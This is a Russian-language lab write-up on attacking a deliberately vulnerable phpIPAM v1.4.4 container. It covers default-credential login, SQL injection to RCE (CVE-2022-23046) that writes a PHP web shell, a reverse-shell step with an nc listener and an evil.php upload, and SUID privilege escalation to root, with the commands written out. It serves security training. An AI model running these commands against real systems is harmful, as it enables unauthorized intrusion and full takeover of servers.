# Лабораторная 5 — Взлом phpIPAM

Уязвимое приложение `phpIPAM v1.4.4` разворачивается через `docker compose up -d` и доступно на `http://localhost:10011`.

---

## 5.1 Дефолтный пароль
Вход с учетными данными по умолчанию.
- Логин: `Admin`
- Пароль: `ipamadmin`

**Пруф:** [Успешный вход](./proof/5.1-default-login.txt) | [Скриншот](./proof/image.png)

---

## 5.2 SQL-инъекция + RCE (CVE-2022-23046)
Эксплуатация уязвимости в параметре `subnet` (app/admin/routing/edit-bgp-mapping-search.php). Через `UNION SELECT ... INTO OUTFILE` загружаем PHP web-shell.

**Запуск эксплойта:**
```bash
python3 exploit.py -url http://localhost:10011 -usr Admin -pwd ipamadmin -cmd 'id' --path /phpipam/uploads
```

**Пруф:** [Вывод эксплойта (RCE от apache)](./proof/5.2-sqli-rce.txt)

---

## 5.3 Persistent reverse shell
Загрузка скрипта для постоянного подключения к атакующему.

**Запуск:**
```bash
# На атакующем:
nc -lvnp 9777

# Загрузка шелла:
bash reverse_shell.sh "http://localhost:10011/uploads/evil.php" "host.docker.internal" "9777"
```

---

## 5.4 LPE через SUID
Повышение привилегий до root через уязвимый бинарный файл с установленным SUID-битом.

**Эксплуатация через web-shell:**
```bash
# Поиск SUID-файлов
find / -perm -4000 2>/dev/null

# Запуск команды через найденный бинарь
/tmp/suid_root 'whoami'
```

**Пруф:** [Выполнение команд от имени root](./proof/5.4-lpe-suid.txt)